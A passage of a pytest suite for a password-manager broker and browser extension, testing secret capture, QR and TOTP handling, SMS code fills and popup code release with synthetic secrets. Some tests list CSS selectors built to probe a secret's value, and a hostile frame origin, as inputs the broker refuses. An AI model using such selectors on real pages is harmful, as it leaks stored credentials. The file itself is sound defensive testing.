    sealed = channel.seal(dict(value=SECRET, facts={}), 'capture:' + 'a' * 32)
    assert channel.open(sealed, 'capture:' + 'a' * 32) is None


def test_extension_read_pins_follow_the_cdp_read_rules(capture_broker):
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE),
                                             Document('SAME', 'https://keys.example.com/frame', 'TOP'),
                                             Document('EVIL', 'https://evil.example.net/frame', 'TOP')]})
    extension.secret = SECRET
    # Attribute and functional selectors could test the secret: refused before the browser sees them.
    for selector in ('input[value^="s"]', '#secret:not(:empty)', 'code:has(b)'):
        assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE, selector=selector) == failure()
    assert 'pin' not in extension.calls
    # Fill-only options are not read options.
    assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE, password_purpose='new-password') == failure()
    assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE, capture_protocol=2) == failure()
    # The extension reads only in the top document: any frame route is refused before the browser sees it.
    for frame, origin in (('SAME', 'https://keys.example.com'), ('EVIL', 'https://evil.example.net')):
        assert read_pin(broker, channel, 4, frame, SECRET_SITE, frame_protocol=1, frame_origin=origin) == failure()
    assert 'pin' not in extension.calls
    # A child frame named without a frame route is refused from its browser chain, and released.
    assert read_pin(broker, channel, 4, 'SAME', SECRET_SITE) == failure()
    assert extension.calls == ['pin', 'release']


def test_capture_refuses_a_page_off_the_record_origin(capture_broker):
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', 'https://keys.example.com/new')]})
    extension.secret = SECRET
    pin = read_pin(broker, channel, 4, 'TOP', 'https://keys.example.com/new')
    assert pin['ok'], pin
    assert capture(broker, pin['target'])['ok'] is False  # The record's URL is dashboard.example.com.
    assert 'read' not in extension.calls and saved_secret(broker) is None


@pytest.mark.parametrize('value', ['', 'two words', 'line\nbreak', 'x' * 4097])
def test_capture_refuses_an_invalid_read_value(capture_broker, value):
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    extension.secret = value
    pin = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    assert capture(broker, pin['target'])['ok'] is False and saved_secret(broker) is None


def test_an_older_extension_gets_no_read_or_child_frame_login_pins_but_keeps_the_rest(capture_broker):
    broker = capture_broker
    extension = FakeExtension({4: [Document('TOP', SECRET_SITE), Document('SAME', 'https://keys.example.com/f', 'TOP')]})
    channel = FakeChannel(broker.extension, extension, version='0.3.0')
    broker.extension.channels[channel.id] = channel
    broker.extension.approved.append(channel.digest)
    assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE) == failure()
    assert pin_password(broker, channel, 4, 'SAME', SECRET_SITE, frame_protocol=1,
                        frame_origin='https://keys.example.com') == failure()
    assert 'pin' not in extension.calls
    # Main-frame logins and cards keep working with the older extension.
    assert pin_password(broker, channel, 4, 'TOP', SECRET_SITE)['ok']
    card = broker.dispatch(dict(action='pin-card-target', card_protocol=1, page_id=f'{channel.id}.4', frame_id='TOP',
                                top_url=SECRET_SITE, selector='#number', field='cc-number', route='extension'))
    assert card['ok'], card


QR_URI = 'otpauth://totp/Synthetic:synthetic-key?secret=JBSWY3DPEHPK3PXPJBSWY3DPEHPK3PXP&issuer=Synthetic'


def test_a_qr_read_pin_is_sealed_as_qr_and_is_for_capture_totp_only(capture_broker):
    broker = capture_broker
    broker.vault.add_entry(broker.vault.find_groups(name='Web', first=True), 'Synthetic QR', 'synthetic-key',
                           'synthetic-qr-password', url=SECRET_SITE)
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    extension.secret = QR_URI  # What the extension decoded from the pinned picture.
    status = broker.dispatch(dict(action='ping'))
    assert status['totp_qr_capture_protocol'] == 1 and status['extension_qr_capture_min_version'] == '0.14.0'
    # read_kind is "qr" only, on a read pin only: refused before the browser sees it.
    for extra in (dict(read_kind='text'), dict(read_kind='QR'), dict(read_kind=True)):
        assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE, **extra) == failure()
    assert pin_password(broker, channel, 4, 'TOP', SECRET_SITE, mode='totp', selector='#otp', read_kind='qr') == failure()
    assert 'pin' not in extension.calls
    # The extension gets the kind in the spec; a text pin's spec is unchanged for older extensions.
    text = read_pin(broker, channel, 4, 'TOP', SECRET_SITE)
    qr = read_pin(broker, channel, 4, 'TOP', SECRET_SITE, read_kind='qr')
    assert text['ok'] and qr['ok']
    assert [p['spec'] for p in extension.pins.values()] == [
        dict(selector='#secret', frame_origin=None), dict(selector='#secret', frame_origin=None, read_kind='qr')]
    # capture-secret never takes a QR pin, and the pin is used up without a read.
    assert capture(broker, qr['target'])['ok'] is False and 'read' not in extension.calls
    assert broker.extension.take(qr['target'], 'read') is None
    # capture-totp --qr reads it and saves the pending key; without --qr it refuses.
    handle = search(broker, 'Synthetic QR')
    metadata = dict(title='Synthetic QR', username='synthetic-key', url=SECRET_SITE, group='Web')
    request = dict(action='capture-totp', totp_capture_protocol=1, handle=handle, metadata=metadata,
                   start_deadline=broker.clock() + 4)
    assert broker.dispatch(dict(request, target=text['target'], read_kind='qr'))['ok'] is False
    qr = read_pin(broker, channel, 4, 'TOP', SECRET_SITE, read_kind='qr')
    assert broker.dispatch(dict(request, target=qr['target']))['ok'] is False
    qr = read_pin(broker, channel, 4, 'TOP', SECRET_SITE, read_kind='qr')
    receipt = broker.dispatch(dict(request, target=qr['target'], read_kind='qr'))
    assert receipt == dict(ok=True, state='pending', totp_configured=False, metadata=metadata,
                           capture_delivery=route.CAPTURE_DELIVERY), receipt
    assert extension.calls.count('read') == 1 and 'JBSWY3DP' not in json.dumps(receipt)


@pytest.mark.parametrize('browser, version', [('helium', '0.13.0'), ('firefox', '0.14.1')])
def test_an_older_extension_gets_no_qr_read_pin_but_keeps_text_reads(capture_broker, browser, version):
    # Firefox needs 0.14.2: older builds may decode a tainted canvas that a content script with <all_urls> can read.
    broker = capture_broker
    extension = FakeExtension({4: [Document('TOP', SECRET_SITE)]})
    channel = FakeChannel(broker.extension, extension, browser=browser, version=version)
    broker.extension.channels[channel.id] = channel
    broker.extension.approved.append(channel.digest)
    assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE, read_kind='qr') == failure()
    assert 'pin' not in extension.calls
    assert read_pin(broker, channel, 4, 'TOP', SECRET_SITE)['ok']


@pytest.mark.parametrize('browser, version', [('chrome', '0.14.0'), ('firefox', BUILT)])
def test_a_qr_read_pin_reaches_a_chromium_or_firefox_extension_from_its_minimum_version(capture_broker, browser, version):
    broker = capture_broker
    extension = FakeExtension({4: [Document('TOP', SECRET_SITE)]})
    channel = FakeChannel(broker.extension, extension, browser=browser, version=version)
    broker.extension.channels[channel.id] = channel
    broker.extension.approved.append(channel.digest)
    pinned = read_pin(broker, channel, 4, 'TOP', SECRET_SITE, read_kind='qr')
    assert pinned['ok'], pinned
    assert [p['spec'] for p in extension.pins.values()] == [dict(selector='#secret', frame_origin=None, read_kind='qr')]
    status = broker.dispatch(dict(action='ping'))
    assert status['extension_qr_capture_firefox_min_version'] == '0.14.2'
    assert status['extension_read_focus_min_version'] == '0.25.0'  # Read pins focus their element (0.61.6).
    assert status['extension_totp_alternation_min_version'] == '0.25.1'  # GitHub's sudo TOTP box (0.61.7).
    assert status['extension_totp_split_min_version'] == '0.33.0'  # One box per digit.
    assert status['extension_code_split_min_version'] == '0.36.0'  # Also for texted codes.
    assert status['extension_focus_refusal_min_version'] == '0.26.0'  # Pins say the page has no focus (0.61.9).
    assert status['pin_focus_refusal_protocol'] == 1


def test_cli_reads_through_the_extension_with_route_or_default(monkeypatch, capsys, capture_broker):
    broker = capture_broker
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    extension.secret = SECRET
    base = ['pin-password-target', '--page-id', f'{channel.id}.4', '--frame-id', 'TOP', '--top-url', SECRET_SITE,
            '--selector', '#secret', '--mode', 'read']
    status, pin, _ = run_cli(monkeypatch, capsys, broker, [*base, '--route', 'extension'])
    assert status == 0 and pin['target_delivery'] == route.DELIVERY, pin
    status, receipt, _ = run_cli(monkeypatch, capsys, broker, [
        'capture-secret', '--target', pin['target'], '--field', 'client_secret', '--new', '--title', 'Synthetic API',
        '--username', 'synthetic-key', '--url', SECRET_SITE, '--group', 'Web'])
    assert status == 0 and receipt['capture_delivery'] == route.CAPTURE_DELIVERY and saved_secret(broker) == SECRET
    # With the extension as the default route, a read pin takes it without --route.
    broker.extension.default_route = 'extension'
    status, pin, _ = run_cli(monkeypatch, capsys, broker, base)
    assert status == 0 and pin['target_delivery'] == route.DELIVERY, pin


def test_cli_keeps_read_pins_on_cdp_for_a_broker_without_extension_capture(monkeypatch, capsys):
    from akdbx import cli
    args = SimpleNamespace(route=None)
    old = dict(default_fill_route='extension')
    assert cli._read_route(args, old) == 'cdp'
    assert cli._read_route(args, dict(old, extension_capture_protocol=1,
                                      extension_capture_delivery='extension-dom-read-v1')) == 'extension'
    assert cli._read_route(SimpleNamespace(route='cdp'), dict(old, extension_capture_protocol=1,
                                                              extension_capture_delivery='extension-dom-read-v1')) == 'cdp'
    new = dict(old, extension_capture_protocol=1, extension_capture_delivery='extension-dom-read-v1')
    assert cli._read_route(SimpleNamespace(route=None, frame_origin='https://keys.example.com'), new) == 'cdp'
    broker = make_broker()
    real = broker.dispatch

    def older(request):
        result = real(request)
        if request.get('action') == 'ping':
            result.pop('extension_capture_protocol')
        return result
    broker.dispatch = older
    channel, _ = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    status, refused, _ = run_cli(monkeypatch, capsys, broker, [
        'pin-password-target', '--page-id', f'{channel.id}.4', '--frame-id', 'TOP', '--top-url', SECRET_SITE,
        '--selector', '#secret', '--mode', 'read', '--route', 'extension'])
    assert status == 1 and 'extension secret capture' in refused['error']


def test_state_messages_sign_the_connection_keys_with_the_broker_identity(tmp_path):
    """The host relays the broker's per-connection key; only the identity signature shows the broker made it."""
    import base64
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives.asymmetric.utils import encode_dss_signature
    from akdbx import broker_identity
    broker = make_broker()
    identity = broker_identity.IdentityStore(tmp_path / 'identity').announce('https://localhost:9443')
    broker.extension.set_identity(identity)
    channel, _ = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    message = broker.extension._state(channel, 'attached')
    statement = dict(type='akdbx-channel', v=1, key_id=identity.key_id, broker_key=route.b64url(channel.broker_public_key),
                     extension_key=KEY)
    raw = base64.urlsafe_b64decode(message['channel_signature'] + '==')
    point = base64.urlsafe_b64decode(identity.public_key + '=')
    key = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256R1(), point)
    key.verify(encode_dss_signature(int.from_bytes(raw[:32], 'big'), int.from_bytes(raw[32:], 'big')),
               broker_identity.canonical_bytes(statement), ec.ECDSA(hashes.SHA256()))
    # Another connection key gets another signature: a host cannot reuse one for its own key.
    other, _ = attach(broker, {5: [Document('TOP', SECRET_SITE)]})
    assert broker.extension._state(other, 'attached')['channel_signature'] != message['channel_signature']


def test_a_version_the_extension_did_not_report_breaks_every_sealed_value():
    """From 0.4.0 the keys bind the reported version: an older extension behind a host that claims 0.4.0 opens nothing."""
    from cryptography.exceptions import InvalidTag
    broker = make_broker()
    channel, _ = attach(broker, {4: [Document('TOP', SECRET_SITE)]})
    sealed = channel.seal(dict(values={}, facts={}), 'fill:' + 'a' * 32)
    assert unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, sealed, 'fill:' + 'a' * 32)
    global BOUND
    bound, BOUND = BOUND, b''  # What extension 0.3.0 derives.
    try:
        with pytest.raises(InvalidTag):
            unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, sealed, 'fill:' + 'a' * 32)
    finally:
        BOUND = bound



def test_a_child_frame_read_pin_without_a_route_takes_cdp_when_the_extension_is_the_default():
    broker = make_broker()
    broker.extension.default_route = 'extension'
    channel, extension = attach(broker, {4: [Document('TOP', SECRET_SITE), Document('SAME', 'https://keys.example.com/f', 'TOP')]})
    calls = []
    broker.passwords.pin = lambda request: calls.append(request) or dict(ok=True, target='c' * 64, expires_in=30,
                                                                       target_delivery='chromium-password-dom-v1')
    request = dict(action='pin-password-target', password_protocol=1, page_id='CDP-PAGE', frame_id='SAME', top_url=SECRET_SITE,
                   selector='#secret', mode='read', capture_protocol=1, frame_protocol=1, frame_origin='https://keys.example.com')
    assert broker.dispatch(request)['ok'] and len(calls) == 1 and 'pin' not in extension.calls


@pytest.mark.parametrize('platform', ['win32', 'darwin', 'linux'])
def test_totp_extension_contract_is_platform_independent(monkeypatch, platform):
    from totp_vectors import URI
    monkeypatch.setattr(route.sys, 'platform', platform)
    broker = make_broker()
    broker.vault.entries[0].otp = URI
    broker.wall_clock = lambda: 1111111111
    channel, extension = attach(broker, {1: [Document('main', LOGIN)]})
    original = extension.handle
    def handle(op, payload):
        if op == 'check-totp':
            extension.calls.append(op)
            assert payload['digits'] == 6 and set(payload) == {'tab_id', 'document_id', 'pin_id', 'chain', 'digits'}
            return {'ok': True}
        return original(op, payload)
    extension.handle = handle
    pin = pin_password(broker, channel, 1, 'main', LOGIN, mode='totp')
    assert pin['ok'], pin
    result = broker.dispatch(dict(action='fill-totp', handle=search(broker), target_url=LOGIN,
                                  target=pin['target'], target_protocol=1))
    assert result == dict(ok=True, filled='totp', target_delivery=route.DELIVERY)
    assert extension.filled == [dict(mode='totp', username='', password='050471')]
    assert extension.calls.index('check-totp') < extension.calls.index('fill')
    assert not broker.dispatch(dict(action='fill-totp', handle=search(broker), target_url=LOGIN,
                                    target=pin['target'], target_protocol=1))['ok']
    assert broker.typer.events == []


def test_totp_pin_rejects_old_extension_before_browser_call():
    broker = make_broker()
    channel, extension = attach(broker, {1: [Document('main', LOGIN)]})
    channel.version = '0.9.0.1'
    assert pin_password(broker, channel, 1, 'main', LOGIN, mode='totp') == failure()
    assert 'pin' not in extension.calls and not extension.filled


def test_totp_frame_origin_must_equal_assertion_and_entry_before_otp_access(monkeypatch):
    import akdbx.broker as module
    broker = make_broker([Entry(url=LOGIN)])
    channel, extension = attach(broker, {1: [Document('main', LOGIN),
                                            Document('child', 'https://auth.example.com/challenge', 'main')]})
    monkeypatch.setattr(module, 'read_configuration', lambda *_: pytest.fail('mismatched frame read OTP'))
    monkeypatch.setattr(module, 'read_pending', lambda *_: pytest.fail('mismatched frame read pending OTP'))
    for target_url, entry_url in [(LOGIN, LOGIN), ('https://auth.example.com/challenge', LOGIN),
                                   (LOGIN, 'https://auth.example.com/login')]:
        broker.vault.entries[0].url = entry_url
        pin = pin_password(broker, channel, 1, 'child', LOGIN, mode='totp', frame_protocol=1,
                           frame_origin='https://auth.example.com')
        assert pin['ok'], pin
        result = broker.dispatch(dict(action='fill-totp', handle=search(broker), target_url=target_url,
                                      target=pin['target'], target_protocol=1))
        assert not result['ok']
    assert not extension.filled and broker.typer.events == []


@pytest.mark.parametrize('boundary', ['preflight', 'receipt'])
def test_totp_extension_rejects_unknown_response_fields_without_secret_output(boundary, capsys, caplog):
    from totp_vectors import URI, KEY as OTP_KEY
    broker = make_broker()
    broker.vault.entries[0].otp = URI
    broker.wall_clock = lambda: 1111111111
    channel, extension = attach(broker, {1: [Document('main', LOGIN)]})
    original = extension.handle
    def handle(op, payload):
        if op == 'check-totp':
            return {'ok': True, **({'code': '050471'} if boundary == 'preflight' else {})}
        result = original(op, payload)
        return {**result, 'secret': OTP_KEY} if op == 'fill' else result
    extension.handle = handle
    pin = pin_password(broker, channel, 1, 'main', LOGIN, mode='totp')
    assert pin['ok'], pin
    result = broker.dispatch(dict(action='fill-totp', handle=search(broker), target_url=LOGIN,
                                  target=pin['target'], target_protocol=1))
    assert result == failure(boundary == 'receipt')
    assert len(extension.filled) == (boundary == 'receipt')
    assert '050471' not in json.dumps(result) and OTP_KEY not in json.dumps(result)
    assert capsys.readouterr() == ('', '') and not caplog.records


# ----- SMS verification codes (pin-code-target --route extension) -------------------
SMS_TEXT = 'G-482913 is your Google verification code.'  # Synthetic only.


def sms_broker(tmp_path, now=None):
    """A broker with one SMS source; its texts arrive through ``sms_message``."""
    from akdbx.sms import SmsInbox
    broker = make_broker(now=now)
    broker.sms = SmsInbox(tmp_path / 'state' / 'sms.json', clock=broker.clock)
    broker.sms_token = broker.sms.add_source('iphone', 'shortcut')
    return broker


def sms_message(broker, text=SMS_TEXT):
    assert broker.sms.receive(broker.sms_token, 'Google', text) == 'kept'
    return broker.dispatch(dict(action='sms-wait', sms_protocol=1))['messages'][0]['id']


def code_pin(broker, channel, document='TOP', *, tab=5, top=TOP, frame_url=TOP, field='one-time-code', **extra):
    request = dict(action='pin-code-target', sms_protocol=1, page_id=f'{channel.id}.{tab}', frame_id=document,
                   top_url=top, frame_url=frame_url, selector='#otp', field=field, route='extension', **extra)
    if frame_url is None:
        del request['frame_url']
    return broker.dispatch(request)


def fill_code(broker, message, target):
    return broker.dispatch(dict(action='fill-sms-code', sms_protocol=1, message=message, target=target,
                                target_protocol=1, start_deadline=broker.clock() + 4))


def inbox(broker):
    return [m['id'] for m in broker.dispatch(dict(action='sms-wait', sms_protocol=1))['messages']]


@pytest.mark.parametrize('platform', ['win32', 'darwin', 'linux'])
def test_an_sms_code_fills_an_extension_pin_once_and_never_returns_the_code(monkeypatch, tmp_path, platform):
    broker = sms_broker(tmp_path)
    monkeypatch.setattr(route.sys, 'platform', platform)
    if platform == 'darwin':
        # The macOS native-field status reads the Accessibility grant; this test runs on any OS.
        import types
        monkeypatch.setitem(sys.modules, 'HIServices', types.SimpleNamespace(AXIsProcessTrusted=lambda: False))
    status = broker.dispatch(dict(action='ping'))
    assert status['extension_code_protocol'] == 1 and status['extension_code_min_version'] == '0.13.0'
    # Every desktop platform has a page route for SMS codes; on macOS it is the only page route.
    assert 'extension' in status['sms_fill_routes']
    if platform == 'darwin':
        assert status['sms_fill_routes'] == ['extension', 'native'] and status['code_browser_configured'] is False
    channel, extension = attach(broker, {5: [Document('TOP', TOP), Document('SAME', TOP + '/otp', 'TOP')]})
    for document, frame_url in (('TOP', TOP), ('SAME', TOP + '/otp')):
        message = sms_message(broker)
        target = code_pin(broker, channel, document, frame_url=frame_url)
        assert target == dict(ok=True, target=target['target'], expires_in=30, field='one-time-code',
                              code_delivery=route.DELIVERY)
        assert extension.pins[max(extension.pins)] == dict(kind='code', spec=dict(
            selector='#otp', field='one-time-code'))
        receipt = fill_code(broker, message, target['target'])
        assert receipt == dict(ok=True, filled='one-time-code', code_delivery=route.DELIVERY)
        assert '482913' not in json.dumps(receipt) and extension.filled[-1] == dict(value='482913')
        # Replay: the pin and the text were both used once.
        assert fill_code(broker, message, target['target']) == dict(ok=False, error='unknown or expired SMS message')
        assert inbox(broker) == []
    assert len(extension.filled) == 2 and broker.typer.events == [] and not broker.extension.pins


def test_a_card_purpose_pin_goes_only_to_an_extension_that_applies_it():
    broker = make_broker([CardEntry()])
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})
    purpose = dict(field_purpose='cc-exp-month')
    # Fill extension 0.17.0 ignores a card purpose: it is never asked for such a pin.
    reported, channel.version = channel.version, '0.17.0.3'
    assert card_pin(broker, channel, 'TOP', 'cc-exp-month', **purpose) == card_failure()
    assert 'pin' not in extension.calls
    channel.version = reported
    # A purpose for another field, a purpose that is not a card field, or old vendor keys refuse first.
    for field, extra in (('cc-number', purpose),
                         ('cc-number', dict(field_purpose='cc-number', processor='stripe', processor_protocol=1)),
                         ('cc-exp', dict(field_purpose='postal-code')),
                         ('cc-number', dict(allow_autocomplete_off=True))):
        assert card_pin(broker, channel, 'TOP', field, **extra) == card_failure()
    assert 'pin' not in extension.calls
    pin = card_pin(broker, channel, 'TOP', 'cc-exp-month', **purpose, allow_autocomplete_off=True)
    assert pin['ok'], pin
    assert [p['spec'] for p in extension.pins.values()] == [dict(
        selector='#number', field='cc-exp-month', field_purpose='cc-exp-month',
        allow_autocomplete_off=True)]


def test_an_older_extension_is_never_asked_for_a_code_pin():
    broker = make_broker()
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})
    channel.version = '0.12.0.7'
    assert code_pin(broker, channel) == card_failure(kind='code')
    assert 'pin' not in extension.calls and not broker.extension.pins


@pytest.mark.parametrize('case', ['no-frame-url', 'other-frame-url', 'foreign-frame', 'same-site-frame', 'webhook-field',
                                  'insecure-top', 'slot', 'purpose'])
def test_a_code_pin_needs_its_exact_frame_url_in_a_frame_of_the_top_origin(case):
    broker = make_broker()
    tabs = {5: [Document('TOP', TOP), Document('FOREIGN', 'https://pay.example.net/otp', 'TOP'),
                Document('SITE', 'https://auth.example.com/otp', 'TOP')],
            6: [Document('PLAIN', 'http://shop.example.com/checkout')]}
    channel, extension = attach(broker, tabs)
    options = {'no-frame-url': dict(frame_url=None), 'other-frame-url': dict(frame_url=TOP + '?other'),
               'foreign-frame': dict(document='FOREIGN', frame_url='https://pay.example.net/otp'),
               'same-site-frame': dict(document='SITE', frame_url='https://auth.example.com/otp'),
               'webhook-field': dict(field='cc-number'),
               'insecure-top': dict(document='PLAIN', tab=6, top='http://shop.example.com/checkout',
                                    frame_url='http://shop.example.com/checkout'),
               'slot': dict(browser_slot='slot1'), 'purpose': dict(field_purpose='one-time-code')}[case]
    result = code_pin(broker, channel, **options)
    if case == 'slot':
        assert result == dict(ok=False, error='browser slot applies only to the cdp route; omit --browser-slot '
                                              'with --route extension')
    else:
        # The CDP route's reason for a frame or page outside the rule (fill extension 0.29.0); else generic.
        reason = {'other-frame-url': 'frame-changed', 'foreign-frame': 'frame-cross-site',
                  'same-site-frame': 'frame-cross-site', 'insecure-top': 'page-insecure'}.get(case)
        assert result == (refusal(reason, 'code fill') if reason else card_failure(kind='code'))
    # A pin the browser made for a refused request is released at once.
    assert not broker.extension.pins and not extension.pins


def test_a_refused_code_fill_spends_the_pin_and_keeps_the_text(tmp_path):
    now = [100.0]
    broker = sms_broker(tmp_path, now)
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})
    message = sms_message(broker)
    # A pin of another kind: spent and refused, and the text goes back to the inbox.
    identity = broker.dispatch(dict(action='pin-identity-target', identity_protocol=1, page_id=f'{channel.id}.5',
                                    frame_id='TOP', top_url=TOP, selector='#given', field='given-name',
                                    route='extension'))
    assert identity['ok'] and fill_code(broker, message, identity['target']) == card_failure(kind='code')
    assert not broker.extension.pins and not extension.pins and inbox(broker) == [message]
    # A code pin cannot fill another kind of field.
    target = code_pin(broker, channel)
    refused = broker.dispatch(dict(action='fill-identity', identity_protocol=1, handle='a' * 64, target=target['target'],
                                   field='given-name', start_deadline=broker.clock() + 4))
    assert refused['ok'] is False and not broker.extension.pins and not extension.pins
    # A webhook-URL pin never takes a code.
    target = code_pin(broker, channel, field='webhook-url')
    assert target['ok'] and fill_code(broker, message, target['target']) == card_failure(kind='code')
    assert not broker.extension.pins and not extension.pins and inbox(broker) == [message]
    # Expired: the broker refuses before any value leaves it.
    target = code_pin(broker, channel)
    now[0] += 30
    assert fill_code(broker, message, target['target']) == card_failure(kind='code')
    assert extension.filled == [] and not broker.extension.pins and not extension.pins and inbox(broker) == [message]
    # The page refused the value (a changed field): not started, so the text stays for a fresh pin.
    extension.fill_state = 'refused'
    target = code_pin(broker, channel)
    assert fill_code(broker, message, target['target']) == card_failure(kind='code')
    assert inbox(broker) == [message]
    # An unanswered fill may have changed the field: uncertain, and the text is used up.
    extension.fill_state = 'uncertain'
    target = code_pin(broker, channel)
    assert fill_code(broker, message, target['target']) == card_failure(True, kind='code')
    assert inbox(broker) == [] and extension.filled == [] and broker.typer.events == []


def test_a_webhook_url_goes_into_an_extension_pin_and_never_into_the_receipt(tmp_path):
    broker = sms_broker(tmp_path)
    broker.unlock_link = SimpleNamespace(origin='https://box.example.test')
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})
    target = code_pin(broker, channel, field='webhook-url')
    receipt = broker.dispatch(dict(action='sms-add-source', sms_protocol=1, name='twilio-us', kind='twilio',
                                   target=target['target'], target_protocol=1, start_deadline=broker.clock() + 4))
    assert receipt == dict(ok=True, name='twilio-us', kind='twilio', filled='webhook-url',
                           code_delivery=route.DELIVERY)
    [value] = extension.filled
    url = value['value']
    assert url.startswith('https://box.example.test/sms/in/') and url not in json.dumps(receipt)
    assert broker.sms.source_for(url.rsplit('/', 1)[1]).name == 'twilio-us'
    # The fill log has the delivery, without the URL.
    [line] = broker.dispatch({'action': 'fill-log'})['lines']
    assert (line['action'], line['outcome'], line['mode'], line['route']) == (
        'sms-add-source', 'filled', 'webhook-url', route.DELIVERY)
    assert url.rsplit('/', 1)[1] not in json.dumps(line)
    # A code pin never receives a webhook URL.
    target = code_pin(broker, channel)
    refused = broker.dispatch(dict(action='sms-add-source', sms_protocol=1, name='other', kind='webhook',
                                   target=target['target'], target_protocol=1, start_deadline=broker.clock() + 4))
    assert refused['ok'] is False and len(extension.filled) == 1 and not broker.extension.pins


def test_a_code_pin_without_a_route_takes_the_brokers_default_route(monkeypatch):
    broker = make_broker()
    channel, extension = attach(broker, {5: [Document('TOP', TOP)]})
    request = dict(action='pin-code-target', sms_protocol=1, page_id=f'{channel.id}.5', frame_id='TOP', top_url=TOP,
                   frame_url=TOP, selector='#otp', field='one-time-code')
    broker.extension.default_route = 'extension'
    assert broker.dispatch(request)['code_delivery'] == route.DELIVERY
    broker.extension.default_route = 'cdp'
    calls = []
    monkeypatch.setattr(broker.code_targets.cdp, 'pin', lambda r: calls.append(r) or dict(ok=True))
    broker.dispatch(request)
    assert calls == [{**{k: v for k, v in request.items() if k != 'sms_protocol'}, 'code_protocol': 1}]


# ----- texted codes in the toolbar popup (fill extension 0.15.0) -----------------
PROBE = 'a' * 32


def popup_codes(broker, channel, probe=PROBE, top=TOP):
    """The popup's sealed list for a focused one-time-code field, checked like background.js checks it."""
    request = dict(kind='totp', probe_id=probe, **facts(top=top, tab=5))
    result = broker.extension.popup(channel, dict(type='request', id='p1', op='match', **request))
    if not result.get('ok'):
        return result
    opened = unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, result['sealed'], 'match')
    # The list answers this live field probe only (PR #88's binding).
    assert opened['facts'] == {k: request[k] for k in ('tab_id', 'document_id', 'chain', 'kind', 'probe_id')}
    return opened['values']['entries']


def release_code(broker, channel, handle, roles=('totp',), top=TOP):
    return popup(broker, channel, 'release', handle=handle, roles=list(roles), formats={}, **facts(top=top, tab=5))


def opened_release(channel, released, handle):
    return unseal(EXTENSION_PRIVATE, EXTENSION_PUBLIC, channel.broker_public_key, released['sealed'], 'release:' + handle)


def test_the_popup_offers_texts_for_a_one_time_code_field_as_metadata_only(tmp_path):
    broker = sms_broker(tmp_path)
    channel, _ = attach(broker, {})
    message = sms_message(broker)
    status = broker.dispatch(dict(action='ping'))
    assert status['extension_popup_sms_protocol'] == 1 and status['extension_popup_sms_min_version'] == '0.15.0'
    [row] = popup_codes(broker, channel)
    assert set(row) == {'kind', 'source', 'sender', 'preview', 'code_length', 'age_seconds', 'handle'}
    assert row['kind'] == 'sms' and row['sender'] == 'Google' and row['code_length'] == 6 and row['source'] == 'iphone'
    assert '482913' not in json.dumps(row) and row['preview'] == '[code] is your Google verification code.'
    assert broker.extension.selections[row['handle']].kind == 'sms'
    # Only a one-time-code field gets texts; a login list never does.
    assert all(e.get('kind') != 'sms' for e in popup(broker, channel, 'match', kind='login', **facts())['entries'])
    # An older extension gets no text rows, and the text stays in the inbox.
    old, _ = attach(broker, {})
    old.version = '0.14.1.7'
    assert popup_codes(broker, old) == []
    assert inbox(broker) == [message]


def test_a_popup_text_is_spent_once_and_only_its_sealed_token_puts_it_back(tmp_path):
    now = [1000.0]
    broker = sms_broker(tmp_path, now=now)
    channel, _ = attach(broker, {})
    message = sms_message(broker)
    [row] = popup_codes(broker, channel)
    # Wrong roles or another page: refused before the text is spent.
    assert release_code(broker, channel, row['handle'], roles=('code',))['ok'] is False
    assert inbox(broker) == [message]
    [row] = popup_codes(broker, channel)
    released = release_code(broker, channel, row['handle'])
    assert set(released) == {'ok', 'sealed'} and '482913' not in json.dumps(released)
    opened = opened_release(channel, released, row['handle'])
    token = opened['values']['restore']
    assert opened == dict(values=dict(code='482913', restore=token),
                          facts=dict(tab_id=5, document_id='TOP', kind='sms', chain=[dict(document_id='TOP', url=TOP)],
                                     roles=['totp'], formats={}))
    # Spent: not in the inbox, not offered again, and the handle is single use.
    assert inbox(broker) == [] and popup_codes(broker, channel) == []
    assert release_code(broker, channel, row['handle'])['ok'] is False

    def restore(by, value):
        return broker.extension.popup(by, dict(type='request', id='p2', op='restore', token=value))
    refused = dict(ok=False, error='extension request refused; page, frame or field not supported')
    # The handle (which a relaying host sees) is not the token; another browser cannot use the token.
    other, _ = attach(broker, {})
    assert restore(channel, row['handle']) == refused and restore(other, token) == refused
    assert inbox(broker) == []
    assert restore(channel, token) == dict(ok=True) and inbox(broker) == [message]
    assert restore(channel, token) == refused  # Once.
    # A token too old puts nothing back.
    [row] = popup_codes(broker, channel)
    token = opened_release(channel, release_code(broker, channel, row['handle']), row['handle'])['values']['restore']
    now[0] += route.RESTORE_TTL
    assert restore(channel, token) == refused and inbox(broker) == []


def test_a_text_expired_or_taken_by_the_agent_is_not_released_and_a_lock_drops_restores(tmp_path):
    broker = sms_broker(tmp_path)
    channel, _ = attach(broker, {})
    message = sms_message(broker)
    [row] = popup_codes(broker, channel)
    # The agent route spent it first: the popup's handle finds no text.
    assert broker.sms.take(message).id == message
    assert release_code(broker, channel, row['handle']) == dict(ok=False, error='text expired or already used; open akdbx again')
    message = sms_message(broker)
    [row] = popup_codes(broker, channel)
    assert release_code(broker, channel, row['handle'])['ok'] and broker.extension.restores
    # A lock clears the inbox, and with it every way to put a released text back.
